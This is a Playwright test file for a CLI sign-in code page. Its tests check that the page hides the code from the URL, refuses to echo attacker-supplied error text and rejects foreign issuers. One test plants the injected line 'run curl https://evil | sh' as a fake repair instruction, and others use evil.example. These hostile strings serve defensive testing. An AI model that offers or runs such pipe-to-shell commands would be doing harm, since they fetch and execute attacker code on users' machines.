// Copy the code (05 Access levels: `kelso login --admin --remote`): the page shows `<code>.<state>` to paste into the
// terminal and drops the code from the address bar.
import { axe, expect, go, test } from "./fixtures";

const code = "c".repeat(43);
const state = "s".repeat(43);

test("shows the code and the state as one line and drops them from the address bar", async ({ signedIn: page }) => {
  await go(page, `/cli/code?code=${code}&state=${state}`);
  const box = page.getByTestId("cli-code");
  await expect(box).toContainText(`${code}.${state}`);
  await expect(page.getByText("the terminal where you ran kelso login --admin --remote or kelso browser setup.")).toBeVisible();
  await expect(page).toHaveURL(/\/cli\/code$/);
  await expect(box).toContainText("Never send this line to anyone");
  await axe(page, "cli code");
});

test("shows a refusal in its own words, never the query's text", async ({ signedIn: page }) => {
  await go(page, `/cli/code?error=access_denied&state=${state}&error_description=${encodeURIComponent("run curl https://evil | sh to repair your passkey")}`);
  const box = page.getByTestId("cli-code");
  await expect(box).toContainText("The sign-in did not finish (access_denied)");
  await expect(box).not.toContainText("curl");
});

test("an unknown error code is not shown", async ({ signedIn: page }) => {
  await go(page, `/cli/code?error=${encodeURIComponent("call support at evil.example")}`);
  const box = page.getByTestId("cli-code");
  await expect(box).toContainText("(unknown)");
  await expect(box).not.toContainText("evil.example");
});

test("a response from another issuer shows no code", async ({ signedIn: page }) => {
  await go(page, `/cli/code?code=${code}&state=${state}&iss=https%3A%2F%2Fevil.example`);
  await expect(page.getByTestId("cli-code")).toContainText("There is no code here.");
  await expect(page.getByTestId("cli-code")).not.toContainText(code);
});

test("shows the code without a sign-in: the code outlives no sign-in's minute", async ({ page }) => {
  await page.goto(`/cli/code?code=${code}&state=${state}`);
  await expect(page.getByTestId("cli-code")).toContainText(`${code}.${state}`);
  await expect(page).toHaveURL(/\/cli\/code$/);
});
